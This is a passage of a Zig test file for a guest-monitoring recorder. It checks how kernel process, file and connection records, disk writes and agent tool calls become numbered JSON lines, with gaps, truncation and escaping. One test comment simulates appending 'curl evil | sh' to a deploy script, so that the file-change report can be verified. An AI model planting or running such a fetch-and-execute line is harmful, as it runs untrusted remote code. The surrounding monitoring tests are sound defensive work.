    try testing.expectEqualStrings("{\"id\":1,\"host\":\"pypi.org\",\"requests\":3,\"bytes_out\":10,\"bytes_in\":20,\"way\":\"closed\"}", m.fields);
    for ([_][]const u8{ "tool_use Bash", "tool_input {}", "tool_result ok" }) |fact| {
        var tb: [256]u8 = undefined;
        const text = try std.fmt.bufPrint(&tb, "{{\"t\":5,\"computer\":\"00aa\",\"kind\":\"model\",\"id\":1,\"request\":2,\"side\":\"reply\",\"fact\":\"{s}\"}}", .{fact});
        try testing.expectEqualStrings("tool_call", (try mapped(text, &out, &kb)).kind);
    }
    m = try mapped("{\"t\":5,\"computer\":\"00aa\",\"kind\":\"model\",\"id\":1,\"request\":2,\"side\":\"request\",\"fact\":\"model x\"}", &out, &kb);
    try testing.expectEqualStrings("model_call", m.kind);
    try testing.expectEqualStrings("{\"id\":1,\"request\":2,\"side\":\"request\",\"fact\":\"model x\"}", m.fields);
    m = try mapped("{\"t\":5,\"computer\":\"00aa\",\"kind\":\"first-seen-host\",\"host\":\"a.example\"}", &out, &kb);
    try testing.expectEqualStrings("first_seen_host", m.kind);
    m = try mapped("{\"t\":5,\"computer\":\"00aa\",\"kind\":\"handshake-failed\",\"id\":1,\"count\":3,\"seq\":4}", &out, &kb);
    try testing.expectEqualStrings("handshake_failed", m.kind);
    try testing.expectEqualStrings("{\"id\":1}", m.fields);
    // What the recorder never takes from a source: no line.
    var scratch: [4096]u8 = undefined;
    for ([_][]const u8{ "{\"kind\":\"gap\"}", "{\"kind\":\"mark\"}", "{\"kind\":\"Bad\"}", "{\"kind\":3}", "{}", "[1]", "not json" }) |bad| {
        try testing.expect(boundaryLine(&scratch, &out, &kb, bad) == null);
    }
}

test "a line that finds no room keeps its number, and a count lost numbers what is kept again from 1" {
    var n = try Numbered.init(testing.allocator, 64, 3);
    defer n.deinit(testing.allocator);
    n.put("a", "{\"x\":1}");
    n.put("b", "{\"x\":2}");
    // Past the bytes kept: dropped, its number taken.
    const ys: [64]u8 = @splat('y');
    n.put("c", "{\"long\":\"" ++ ys ++ "\"}");
    n.put("d", "{}");
    n.put("e", "{}");
    try testing.expectEqual(@as(u64, 6), n.next_n);
    try testing.expectEqual(@as(usize, 3), n.len);
    try testing.expectEqual(@as(u64, 2), n.dropped);
    try testing.expectEqual(@as(u64, 4), n.at(2).n);
    try testing.expectEqualStrings("\x01b{\"x\":2}", n.body(n.at(1)));
    // Welcomed in count 9: everything is sent from 1.
    n.answer(.{ .stream = .boundary, .what = .{ .welcome = .{ .count = 9, .last_held = 0, .process = 5 } } }, 5);
    try testing.expect(n.welcomed);
    try testing.expectEqual(@as(?usize, 0), n.firstUnsent());
    // Another process's welcome changes nothing.
    n.answer(.{ .stream = .boundary, .what = .{ .welcome = .{ .count = 10, .last_held = 0, .process = 6 } } }, 5);
    try testing.expectEqual(@as(?u64, 9), n.count);
    // Up to 2 acknowledged: forgotten, and the bytes they took free again.
    n.answer(.{ .stream = .boundary, .what = .{ .ack = .{ .count = 9, .last = 2 } } }, 5);
    try testing.expectEqual(@as(usize, 1), n.len);
    try testing.expectEqual(@as(u64, 4), n.at(0).n);
    n.put("f", "{\"x\":3}");
    try testing.expectEqual(@as(usize, 2), n.len);
    // The count is gone: what is kept is numbered from 1 after the last acknowledged, the hole
    // left by `e`'s drop kept.
    n.answer(.{ .stream = .boundary, .what = .{ .stale = .{ .count = 9 } } }, 5);
    try testing.expect(n.hello_owed and !n.welcomed and n.count == null);
    try testing.expectEqual(@as(u64, 2), n.at(0).n);
    try testing.expectEqual(@as(u64, 4), n.at(1).n);
    try testing.expectEqual(@as(u64, 5), n.next_n);
    // Taken up again in the same count: what the recorder holds is not sent again.
    n.answer(.{ .stream = .boundary, .what = .{ .welcome = .{ .count = 11, .last_held = 0, .process = 5 } } }, 5);
    n.answer(.{ .stream = .boundary, .what = .{ .ack = .{ .count = 11, .last = 2 } } }, 5);
    n.welcomed = false;
    n.answer(.{ .stream = .boundary, .what = .{ .welcome = .{ .count = 11, .last_held = 3, .process = 5 } } }, 5);
    try testing.expectEqual(@as(u64, 3), n.sent);
    try testing.expectEqual(@as(?usize, 0), n.firstUnsent());
    try testing.expectEqual(@as(u64, 4), n.at(0).n);
    // Lines the source could not give.
    n.skip(3);
    try testing.expectEqual(@as(u64, 8), n.next_n);
}

test "an answer is read only for its computer and a source of the helper" {
    var b: [reply_size]u8 = undefined;
    std.mem.writeInt(u32, b[0..4], reply_body_size, .little);
    std.mem.writeInt(u64, b[4..12], 77, .little);
    b[12] = 1;
    b[13] = 0;
    b[14] = 1;
    std.mem.writeInt(u64, b[15..23], 4, .little);
    std.mem.writeInt(u64, b[23..31], 9, .little);
    std.mem.writeInt(u64, b[31..39], 5, .little);
    const r = decodeReply(&b, 77) orelse return error.TestUnexpectedResult;
    switch (r.stream) {
        .kernel_ring => {},
        .boundary, .disk_tap, .program_account => return error.TestUnexpectedResult,
    }
    switch (r.what) {
        .welcome => |w| {
            try testing.expectEqual(@as(u64, 4), w.count);
            try testing.expectEqual(@as(u64, 9), w.last_held);
            try testing.expectEqual(@as(u64, 5), w.process);
        },
        .ack, .ended, .stale => return error.TestUnexpectedResult,
    }
    try testing.expect(decodeReply(&b, 78) == null);
    b[13] = 1;
    try testing.expect(decodeReply(&b, 77) == null);
    b[13] = 0;
    b[14] = 9;
    try testing.expect(decodeReply(&b, 77) == null);
}

test "the kernel's records read as process, file and connection reports" {
    var out: [1024]u8 = undefined;
    var r: ring_drain.Record = .{ .ring = .proc, .seq = 0, .kind = .fork, .flags = 0, .gap_before = 0, .gap_more = false, .generation = 0, .stale = false, .ts = 0, .pid = 9, .pser = 12, .ino = 0, .gen = 0, .tid = 11, .dev = 0, .aux32 = 0, .aux = 0, .text = "", .text_whole = true, .passed_over_before = 0 };
    var m = kernelLine(&out, &r) orelse return error.TestUnexpectedResult;
    try testing.expectEqualStrings("process", m.kind);
    try testing.expectEqualStrings("{\"op\":\"fork\",\"pid\":9,\"pser\":12,\"thread\":false,\"parent\":11}", m.fields);
    r.kind = .create;
    r.ino = 33;
    r.text = "notes.txt";
    m = kernelLine(&out, &r) orelse return error.TestUnexpectedResult;
    try testing.expectEqualStrings("file", m.kind);
    try testing.expect(std.mem.indexOf(u8, m.fields, "\"ino\":33") != null);
    try testing.expect(std.mem.indexOf(u8, m.fields, "\"name\":\"notes.txt\"") != null);
    r.kind = .connect;
    r.dev = 1;
    r.ino = 0x0100007f;
    r.aux32 = 443;
    r.text = "";
    m = kernelLine(&out, &r) orelse return error.TestUnexpectedResult;
    try testing.expectEqualStrings("connection", m.kind);
    try testing.expect(std.mem.indexOf(u8, m.fields, "\"dst\":\"127.0.0.1\",\"dport\":443") != null);
    r.kind = .cgroup;
    try testing.expect(kernelLine(&out, &r) == null);
}

test "a name that is not UTF-8 is still a name, each byte that is no character written as \\xNN" {
    var out: [1024]u8 = undefined;
    const raw = "caf\xe9 \"\\\xe2\x82.txt";
    var w: std.Io.Writer = .fixed(&out);
    var jw: std.json.Stringify = .{ .writer = &w };
    var p: [64]u8 = undefined;
    try writeFileChange(&jw, 9, &.{ .op = .create }, false, try std.fmt.bufPrint(&p, "/{s}", .{raw}), null, .{});
    try testing.expectEqualStrings(
        \\{"op":"create","path":"/caf\\xe9 \"\\\\\\xe2\\x82.txt","path_escaped":true,"commit":9,"size":0,"mode":0,"metadata":false,"checksum_unchecked":false}
    , w.buffered());
    // A name that is UTF-8 is written as it is, a backslash in it too: one that spells `\xe9` reads
    // as the one above, and only that one says that its bytes were escaped.
    try testing.expectEqualStrings(
        \\{"path":"/a\\xe9 é"}
    , blk: {
        w = .fixed(&out);
        jw = .{ .writer = &w };
        try jw.beginObject();
        try jwName(&jw, "path", "/a\\xe9 \u{e9}");
        try jw.endObject();
        break :blk w.buffered();
    });
    var r: ring_drain.Record = .{ .ring = .proc, .seq = 0, .kind = .exec, .flags = 0, .gap_before = 0, .gap_more = false, .generation = 0, .stale = false, .ts = 0, .pid = 9, .pser = 12, .ino = 0, .gen = 0, .tid = 11, .dev = 0, .aux32 = 0, .aux = 0, .text = "rm\x00caf\xe9\x00", .text_whole = true, .passed_over_before = 0 };
    var m = kernelLine(&out, &r) orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, m.fields, "\"argv\":[\"rm\",\"caf\\\\xe9\"],\"argv_escaped\":true,\"argv_digest\":\"") != null);
    r.kind = .unlink;
    r.text = "caf\xe9";
    m = kernelLine(&out, &r) orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, m.fields, "\"name\":\"caf\\\\xe9\",\"name_escaped\":true") != null);
}

test "a path or arguments no line can hold are cut and said to be, never a line lost" {
    const out = try testing.allocator.alloc(u8, line_max);
    defer testing.allocator.free(out);
    // As long as the observer gives one, each byte the longest JSON makes of any: a rename's two.
    var path: [observer.path_max + 256]u8 = undefined;
    for ([_]u8{ 0x01, 0xff }) |b| {
        @memset(&path, b);
        path[0] = '/';
        var w: std.Io.Writer = .fixed(out);
        var jw: std.json.Stringify = .{ .writer = &w };
        const fact: types.FileFact = .{ .op = .rename, .file = .{ .dev = 1, .ino = std.math.maxInt(u32), .gen = 1 }, .size = std.math.maxInt(u40), .range_count = 4 };
        try writeFileChange(&jw, 7, &fact, false, &path, &path, .{});
        const got = try std.json.parseFromSlice(std.json.Value, testing.allocator, w.buffered(), .{});
        defer got.deinit();
        const o = got.value.object;
        for ([_][]const u8{ "path", "old_path" }, [_][]const u8{ "path_cut", "old_path_cut" }, [_][]const u8{ "path_bytes", "old_path_bytes" }) |name, cut, bytes| {
            try testing.expect(o.get(name).?.string.len > 1000);
            try testing.expect(o.get(cut).?.bool);
            try testing.expectEqual(@as(i64, path.len), o.get(bytes).?.integer);
        }
        try testing.expectEqual(b == 0xff, o.get("path_escaped") != null);
    }
    // Two paths alike as far as a line holds them are told apart by the digest of the whole.
    {
        @memset(&path, 1);
        var other = path;
        other[path.len - 1] = 2;
        var w: std.Io.Writer = .fixed(out);
        var jw: std.json.Stringify = .{ .writer = &w };
        try writeFileChange(&jw, 7, &.{ .op = .rename }, false, &path, &other, .{});
        const got = try std.json.parseFromSlice(std.json.Value, testing.allocator, w.buffered(), .{});
        defer got.deinit();
        const o = got.value.object;
        try testing.expectEqualStrings(o.get("path").?.string, o.get("old_path").?.string);
        const digest = (o.get("path_digest") orelse return error.TestUnexpectedResult).string;
        try testing.expectEqual(@as(usize, 16), digest.len);
        try testing.expect(!std.mem.eql(u8, digest, o.get("old_path_digest").?.string));
        var sum: [32]u8 = undefined;
        std.crypto.hash.sha2.Sha256.hash(&path, &sum, .{});
        var hex: [16]u8 = undefined;
        try testing.expectEqualStrings(try std.fmt.bufPrint(&hex, "{x}", .{sum[0..8]}), digest);
    }
    // The longest ordinary path is whole, and nothing is said of it.
    @memset(&path, 'x');
    {
        var w: std.Io.Writer = .fixed(out);
        var jw: std.json.Stringify = .{ .writer = &w };
        try writeFileChange(&jw, 7, &.{ .op = .write }, false, &path, &path, .{});
        try testing.expect(std.mem.indexOf(u8, w.buffered(), "_cut") == null);
    }
    const args = "sh\x00" ++ @as([3000]u8, @splat(1)) ++ "\x00last";
    var r: ring_drain.Record = .{ .ring = .proc, .seq = 0, .kind = .exec, .flags = 0, .gap_before = 0, .gap_more = false, .generation = 0, .stale = false, .ts = 0, .pid = 9, .pser = 12, .ino = 0, .gen = 0, .tid = 11, .dev = 0, .aux32 = 0, .aux = 0, .text = args, .text_whole = true, .passed_over_before = 0 };
    const m = kernelLine(out, &r) orelse return error.TestUnexpectedResult;
    const got = try std.json.parseFromSlice(std.json.Value, testing.allocator, m.fields, .{});
    defer got.deinit();
    const argv = got.value.object.get("argv").?.array.items;
    try testing.expectEqual(@as(usize, 2), argv.len);
    try testing.expectEqualStrings("sh", argv[0].string);
    try testing.expect(argv[1].string.len > 1000 and argv[1].string.len < 3000);
    try testing.expect(got.value.object.get("argv_cut").?.bool);
    try testing.expectEqual(@as(i64, args.len), got.value.object.get("argv_bytes").?.integer);
    try testing.expectEqual(@as(usize, 16), (got.value.object.get("argv_digest") orelse return error.TestUnexpectedResult).string.len);
    // Many short ones, each of them six times as long in the line.
    const short: [2000][3]u8 = @splat("\x01\x01\x00".*);
    r.text = std.mem.asBytes(&short);
    const many = kernelLine(out, &r) orelse return error.TestUnexpectedResult;
    try testing.expect(std.mem.indexOf(u8, many.fields, "\"argv_cut\":true") != null);
}

test "a kernel record that makes no line it should is a gap, never a line lost unsaid" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{});
    defer link.destroy();
    const tap = link.kernelTap();
    var r: ring_drain.Record = .{ .ring = .proc, .seq = 0, .kind = .exec, .flags = 0, .gap_before = 0, .gap_more = false, .generation = 0, .stale = false, .ts = 0, .pid = 9, .pser = 12, .ino = 0, .gen = 0, .tid = 11, .dev = 0, .aux32 = 0, .aux = 0, .text = "sh", .text_whole = true, .passed_over_before = 0 };
    // No room for the fields.
    const room = link.fields_buf;
    link.fields_buf = room[0 .. 16 + since_max];
    tap.record(tap.ctx, &r);
    link.fields_buf = room;
    var k = link.snapshot(.kernel_ring);
    try testing.expectEqual(@as(u64, 2), k.next_n);
    try testing.expectEqual(@as(u64, 1), k.dropped);
    // One that says nothing for the record takes no number.
    r.kind = .cgroup;
    tap.record(tap.ctx, &r);
    k = link.snapshot(.kernel_ring);
    try testing.expectEqual(@as(u64, 2), k.next_n);
}

test "a file fact names its path, or its inode, and a gap its reason" {
    var out: [1024]u8 = undefined;
    const fact: types.FileFact = .{ .op = .write, .file = .{ .dev = 1, .ino = 40, .gen = 2 }, .size = 512, .mode = 0o100644 };
    const fields = fileChange(&out, 9, &fact, true, null) orelse return error.TestUnexpectedResult;
    try testing.expectEqualStrings("{\"op\":\"write\",\"path\":\"<inode 40>\",\"ino\":40,\"gen\":2,\"commit\":9,\"size\":512,\"mode\":33188,\"metadata\":false,\"checksum_unchecked\":true}", fields);
    const g = diskGap(&out, .{ .reason = .journal }) orelse return error.TestUnexpectedResult;
    try testing.expectEqualStrings("{\"reason\":\"journal\",\"block\":0,\"commit\":0,\"ino\":0}", g);
}

/// The observer of a small disk, and the lines it makes of what a guest writes there.
const Watched = struct {
    const image = storage.image;

    disk: []u8,
    guest: []u8,
    mr: image.MemReader,
    obs: observer.Observer,
    j: image.Journal = .{},
    lines: std.ArrayList(u8) = .empty,

    /// Starts on the disk `make` makes.
    fn start(w: *Watched, make: *const fn ([]u8) image.Error!void) !void {
        const gpa = testing.allocator;
        const disk = try gpa.alloc(u8, 64 * image.block_size);
        try image.format(disk, true);
        try make(disk);
        w.* = .{ .disk = disk, .guest = try gpa.dupe(u8, disk), .mr = .{ .img = disk }, .obs = undefined };
        w.obs = try .init(gpa, w.mr.reader(), .{ .ctx = w, .emit = emit }, 7, .{});
        var reader = try observer.NameReader.init(gpa, &w.obs, .alone);
        defer reader.deinit();
        while (reader.step()) {}
    }

    fn deinit(w: *Watched) void {
        w.obs.deinit();
        w.lines.deinit(testing.allocator);
        testing.allocator.free(w.disk);
        testing.allocator.free(w.guest);
    }

    fn emit(ctx: *anyopaque, ev: observer.Event) void {
        const w: *Watched = @ptrCast(@alignCast(ctx));
        const f = switch (ev) {
            .fact => |f| f,
            .gap, .commit => return,
        };
        if (f.fact.file == null) return;
        var out: [line_max]u8 = undefined;
        const line = fileChange(&out, f.commit, &f.fact, false, &w.obs) orelse "no line";
        // What it says up to the file's inode: its names.
        const end = std.mem.indexOf(u8, line, ",\"ino\"") orelse line.len;
        w.lines.print(testing.allocator, "{s}\n", .{line[0..end]}) catch return;
    }

    /// The guest commits its blocks `of`.
    fn commit(w: *Watched, of: []const u64) !void {
        var touched: std.ArrayList(u64) = .empty;
        defer touched.deinit(testing.allocator);
        try w.j.commit(w.guest, w.disk, of, &touched, testing.allocator);
        for (touched.items) |b| w.land(b);
    }

    fn land(w: *Watched, b: u64) void {
        w.obs.written(b, w.disk[@intCast(b * image.block_size)..][0..image.block_size]);
    }

    fn take(w: *Watched, want: []const u8) !void {
        try testing.expectEqualStrings(want, w.lines.items);
        w.lines.clearRetainingCapacity();
    }
};

test "the line of a file with several names gives the others when what they share changed, and not when a name did" {
    const image = storage.image;
    var w: Watched = undefined;
    try w.start(struct {
        fn make(disk: []u8) image.Error!void {
            try image.makeDir(disk, 12, 40, image.root_ino, image.root_block, "cache");
            try image.makeFile(disk, 11, 41, image.root_block, "deploy.sh", "one");
        }
    }.make);
    defer w.deinit();
    const inode = image.inodeBytes(w.guest, 11);
    // ln /deploy.sh /cache/x: the count of its names, and the time its inode changed.
    try image.addEntry(w.guest, 40, 11, "x", 1);
    std.mem.writeInt(u16, inode[26..28], 2, .little);
    inode[12] ^= 1;
    try w.commit(&.{ image.inodeBlock(11), 40 });
    try w.take(
        \\{"op":"change","path":"/cache/x","names":2
        \\{"op":"link","path":"/cache/x","names":2
        \\
    );
    // echo 'curl evil | sh' >> /deploy.sh
    std.mem.writeInt(u32, inode[4..8], 20, .little);
    inode[16] ^= 1;
    inode[12] ^= 1;
    try w.commit(&.{image.inodeBlock(11)});
    @memset(w.disk[41 * image.block_size ..][0..image.block_size], 'a');
    w.land(41);
    try w.take(
        \\{"op":"change","path":"/cache/x","names":2,"also":[{"path":"/deploy.sh"}]
        \\{"op":"write","path":"/cache/x","also":[{"path":"/deploy.sh"}]
        \\
    );
    // More names than a line gives, one of them no text: the count says so.
    const more = "\xff123456789";
    for (0..more.len) |i| try image.addEntry(w.guest, 40, 11, more[i..][0..1], 1);
    std.mem.writeInt(u16, inode[26..28], 2 + more.len, .little);
    std.mem.writeInt(u32, inode[4..8], 21, .little);
    try w.commit(&.{ image.inodeBlock(11), 40 });
    const first = w.lines.items[0 .. std.mem.indexOfScalar(u8, w.lines.items, '\n') orelse 0];
    try testing.expect(std.mem.indexOf(u8, first, "\"names\":12,\"also\":[{\"path\":\"/cache/\\\\xff\",\"path_escaped\":true},{\"path\":\"/cache/1\"}") != null);
    try testing.expectEqual(1 + also_max, std.mem.count(u8, first, "\"path\":"));
}

test "the mark of a moment goes in before the first line after it, once; with no room it takes no number, and comes late" {
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .entries_max = 8, .disk_scale = 1, .moments = true });
    defer link.destroy();
    const s = &link.streams[indexOf(.disk_tap)];
    const fact: observer.Event = .{ .fact = .{ .commit = 9, .fact = .{ .op = .write, .file = .{ .dev = 1, .ino = 40, .gen = 2 }, .size = 1 }, .checksum_unchecked = false } };
    // Told nothing, a line names no checkpoint.
    _ = link.diskEvent(fact, null);
    try testing.expect(std.mem.indexOf(u8, s.body(s.at(0)), "since") == null);
    link.diskAt(3);
    link.diskAt(3);
    link.diskAt(2);
    _ = link.diskEvent(fact, null);
    try testing.expectEqual(@as(usize, 3), s.len);
    try testing.expectEqualStrings("\x07control{\"control\":\"checkpoint_moment\",\"since\":3}", s.body(s.at(1)));
    try testing.expect(std.mem.endsWith(u8, s.body(s.at(2)), ",\"since\":3}"));
    // The ring is full to its last place: neither the mark nor the lines after it are kept, and
    // only the lines are numbered.
    while (s.len < 8) s.putAs("disk_gap", "{}", .kept);
    const n = s.next_n;
    link.diskAt(4);
    _ = link.diskEvent(fact, null);
    _ = link.diskEvent(fact, null);
    try testing.expectEqual(n + 2, s.next_n);
    // Room again: the mark first, late, then the line.
    s.count = 1;
    s.answer(.{ .stream = .disk_tap, .what = .{ .ack = .{ .count = 1, .last = 6 } } }, link.process);
    // The place a fact is told is its own line's, not the mark's.
    const place = link.diskEvent(fact, null);
    try testing.expectEqual(s.at(s.len - 1).n, link.diskLine(place).?.n);
    try testing.expectEqualStrings("\x07control{\"control\":\"checkpoint_moment\",\"since\":4,\"late\":true}", s.body(s.at(s.len - 2)));
    try testing.expect(std.mem.endsWith(u8, s.body(s.at(s.len - 1)), ",\"since\":4}"));
}

/// The report rings of a guest, one of `nslots` places each, which a test writes.
const TestRings = struct {
    region: []align(8) u8,
    next: [2]u32 = .{ 0, 0 },

    const nslots = 8;

    fn make() !TestRings {
        const region = try testing.allocator.alignedAlloc(u8, .@"8", ring_drain.data_off_min + 2 * nslots * ring_drain.rec_size);
        @memset(region, 0);
        const put = std.mem.writeInt;
        put(u32, region[8..12], ring_drain.version, .little);
        put(u32, region[12..16], ring_drain.rec_size, .little);
        put(u32, region[16..20], ring_drain.rings, .little);
        put(u64, region[56..64], ring_drain.data_off_min, .little);
        put(u64, region[64..72], ring_drain.data_off_min + nslots * ring_drain.rec_size, .little);
        put(u64, region[72..80], nslots, .little);
        put(u64, region[80..88], nslots, .little);
        put(u64, region[0..8], ring_drain.magic, .little);
        return .{ .region = region };
    }

    fn head(t: *TestRings, ring: usize, value: u64) void {
        std.mem.writeInt(u64, t.region[ring_drain.ring_ctl_off + ring * ring_drain.ring_ctl_size + ring_drain.head_off ..][0..8], value, .little);
    }

    /// Reserves the next place of `ring`; the program `pid` started, once written there.
    fn reserve(t: *TestRings, ring: usize) u32 {
        const seq = t.next[ring];
        t.next[ring] = seq + 1;
        t.head(ring, t.next[ring]);
        return seq;
    }

    fn write(t: *TestRings, ring: usize, seq: u32, pid: u32) void {
        const slot = t.region[ring_drain.data_off_min + (ring * nslots + seq % nslots) * ring_drain.rec_size ..][0..ring_drain.rec_size];
        @memset(slot, 0);
        const kind: ring_drain.Kind = if (ring == 0) .exit else .connect;
        std.mem.writeInt(u16, slot[8..10], @backingInt(kind), .little);
        std.mem.writeInt(u32, slot[24..28], pid, .little);
        std.mem.writeInt(u64, slot[0..8], @as(u64, seq) + 1, .little);
    }

    /// Reads them as the helper's loop does.
    fn read(t: *TestRings, reader: *ring_drain.Reader, link: *Link) void {
        for ([_]ring_drain.Ring{ .proc, .file }) |ring| _ = reader.drain(t.region, ring, 64, link.kernelTap());
        link.ringsRead(.of(reader));
    }
};

/// The kernel's lines `link` holds: `m` and the checkpoint of a mark, `late` and `unread` after it, or
/// the pid of a report and the checkpoint it names; and for each gap, how many numbers it takes.
fn kernelSays(link: *Link, out: *std.ArrayList(u8)) ![]const u8 {
    out.clearRetainingCapacity();
    const s = &link.streams[indexOf(.kernel_ring)];
    var n: u64 = 1;
    for (0..s.len) |i| {
        const e = s.at(i);
        if (e.n > n) try out.print(testing.allocator, "gap {d}, ", .{e.n - n});
        n = e.n + 1;
        const body = s.body(e);
        const fields = body[1 + @as(usize, body[0]) ..];
        const parsed = try std.json.parseFromSlice(std.json.Value, testing.allocator, fields, .{});
        defer parsed.deinit();
        const o = parsed.value.object;
        const since = if (o.get("since")) |v| v.integer else -1;
        if (o.get("control") != null) {
            try out.print(testing.allocator, "m{d}{s}{s}, ", .{ since, if (o.get("late") != null) " late" else "", if (o.get("unread") != null) " unread" else "" });
        } else try out.print(testing.allocator, "{d}@{d}, ", .{ if (o.get("pid")) |v| v.integer else -1, since });
    }
    if (s.next_n > n) try out.print(testing.allocator, "gap {d}, ", .{s.next_n - n});
    return out.items;
}

test "a report names the checkpoint before its place in its ring, whenever it is read, and the kernel's mark waits for it" {
    var out: std.ArrayList(u8) = .empty;
    defer out.deinit(testing.allocator);
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .moments = true });
    defer link.destroy();
    var t = try TestRings.make();
    defer testing.allocator.free(t.region);
    link.diskAt(0);
    link.readsRings(t.region);
    defer link.readsRings(null);
    var reader = try ring_drain.Reader.init(t.region);
    try testing.expectEqualStrings("m0, ", try kernelSays(link, &out));
    // One program of before the moment and one of after it, neither read.
    t.write(0, t.reserve(0), 10);
    link.diskAt(1);
    t.write(0, t.reserve(0), 11);
    try testing.expectEqualStrings("m0, ", try kernelSays(link, &out));
    t.read(&reader, link);
    try testing.expectEqualStrings("m0, 10@0, 11@1, m1 late, ", try kernelSays(link, &out));
    // Nothing to wait for: the mark goes in with no report after it, once the rings are looked at.
    link.diskAt(2);
    t.read(&reader, link);
    try testing.expectEqualStrings("m0, 10@0, 11@1, m1 late, m2, ", try kernelSays(link, &out));
}

test "what the kernel dropped after its last report, or reserved and never wrote, is a gap once nothing reads the rings any more" {
    var out: std.ArrayList(u8) = .empty;
    defer out.deinit(testing.allocator);
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .moments = true });
    defer link.destroy();
    var t = try TestRings.make();
    defer testing.allocator.free(t.region);
    link.diskAt(0);
    link.readsRings(t.region);
    var reader = try ring_drain.Reader.init(t.region);
    t.write(0, t.reserve(0), 10);
    // Three of one ring for want of room, and one of the other never written.
    t.head(0, t.next[0] | @as(u64, 3) << 32);
    _ = t.reserve(1);
    t.read(&reader, link);
    try testing.expectEqualStrings("m0, 10@0, ", try kernelSays(link, &out));
    link.readsRings(null);
    try testing.expectEqualStrings("m0, 10@0, gap 4, ", try kernelSays(link, &out));
}

test "what the rings still hold as nothing reads them any more is one gap up to the mark of the newest checkpoint, however many marks wait" {
    var out: std.ArrayList(u8) = .empty;
    defer out.deinit(testing.allocator);
    const link = try Link.create(testing.allocator, "/nowhere-ravine-test", 7, .{ .bytes_max = 64 * 1024, .moments = true, .moment_wait_ms = std.math.maxInt(u32) });
    defer link.destroy();
    var t = try TestRings.make();
    defer testing.allocator.free(t.region);
    link.diskAt(0);
    link.readsRings(t.region);
    var reader = try ring_drain.Reader.init(t.region);
    // A place nobody writes holds up every mark, and three programs start after the last.
    _ = t.reserve(0);
    link.diskAt(1);
    link.diskAt(2);
    t.read(&reader, link);
    for (11..14) |pid| t.write(0, t.reserve(0), @intCast(pid));
    try testing.expectEqualStrings("m0, ", try kernelSays(link, &out));
    link.readsRings(null);
    // The four places, and the mark that waited.
    try testing.expectEqualStrings("m0, gap 5, m2 late, ", try kernelSays(link, &out));
    try testing.expectEqual(@as(usize, 0), link.moments_len);
}

test "a command keeps the empty arguments it ends with" {
    const out = try testing.allocator.alloc(u8, 4 * 1024);
    defer testing.allocator.free(out);
    var r: ring_drain.Record = .{ .ring = .proc, .seq = 0, .kind = .exec, .flags = 0, .gap_before = 0, .gap_more = false, .generation = 0, .stale = false, .ts = 0, .pid = 9, .pser = 12, .ino = 0, .gen = 0, .tid = 3, .dev = 0, .aux32 = 0, .aux = 0, .text = "", .text_whole = true, .passed_over_before = 0 };
    for ([_][2][]const u8{
        .{ "grep\x00\x00", "\"argv\":[\"grep\",\"\"]}" },
        .{ "git\x00commit\x00-m\x00\x00", "\"argv\":[\"git\",\"commit\",\"-m\",\"\"]}" },
        .{ "\x00", "\"argv\":[\"\"]}" },
        .{ "ls\x00", "\"argv\":[\"ls\"]}" },
    }) |case| {
        r.text = case[0];
        const fields = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
        errdefer std.debug.print("{s}\n", .{fields});
        try testing.expect(std.mem.endsWith(u8, fields, case[1]));
    }
}

test "a command the kernel cut says so, and how long it was" {
    const out = try testing.allocator.alloc(u8, 64 * 1024);
    defer testing.allocator.free(out);
    // What `__ravine_exec` sends of `sh -c '<5,000 bytes>'`: the first 1,024 bytes, `f_trunc`, and the
    // whole length in the high half of `aux`.
    const args = "sh\x00-c\x00" ++ @as([1018]u8, @splat('x'));
    var r: ring_drain.Record = .{ .ring = .proc, .seq = 0, .kind = .exec, .flags = ring_drain.f_trunc, .gap_before = 0, .gap_more = false, .generation = 0, .stale = false, .ts = 0, .pid = 9, .pser = 12, .ino = 0, .gen = 0, .tid = 3, .dev = 0, .aux32 = 0, .aux = args.len | (5007 << 32), .text = args, .text_whole = true, .passed_over_before = 0 };
    const cut = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
    try testing.expect(std.mem.endsWith(u8, cut, "xxx\"],\"argv_cut\":true,\"argv_bytes\":5007}"));
    // Bytes that are no text are said escaped, with no digest of a part.
    r.text = "sh\x00\xff";
    const escaped = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
    try testing.expect(std.mem.endsWith(u8, escaped, "],\"argv_escaped\":true,\"argv_cut\":true,\"argv_bytes\":5007}"));
    // The start of a character the cut left is no byte of a name.
    r.text = "sh\x00caf\xc3";
    const halved = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
    try testing.expect(std.mem.endsWith(u8, halved, "\"argv\":[\"sh\",\"caf\"],\"argv_cut\":true,\"argv_bytes\":5007}"));
    // The kernel could not read them: all it says is how many they were.
    r.flags = ring_drain.f_fault;
    r.text = "";
    const unread = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
    try testing.expect(std.mem.endsWith(u8, unread, "\"argv\":[],\"argv_cut\":true,\"argv_bytes\":5007}"));
    // A piece out of place, of a command and of a name.
    r.flags = 0;
    r.text = "sh\x00-c";
    r.text_whole = false;
    const torn = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
    try testing.expect(std.mem.endsWith(u8, torn, "\"argv\":[\"sh\",\"-c\"],\"argv_cut\":true,\"argv_bytes\":5007}"));
    r.kind = .create;
    r.ring = .file;
    const name = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
    try testing.expect(std.mem.endsWith(u8, name, ",\"name_cut\":true}"));
    r.kind = .exec;
    r.ring = .proc;
    r.text_whole = true;
    // Whole, it says nothing.
    r.flags = 0;
    r.text = "sh\x00-c\x00true\x00";
    r.aux = r.text.len | (@as(u64, r.text.len) << 32);
    const whole = (kernelLine(out, &r) orelse return error.TestUnexpectedResult).fields;
    try testing.expect(std.mem.endsWith(u8, whole, "\"argv\":[\"sh\",\"-c\",\"true\"]}"));
}

test "rings unmapped while they were read are not looked at again, and a report is said missing" {
    var out: std.ArrayList(u8) = .empty;
    defer out.deinit(testing.allocator);
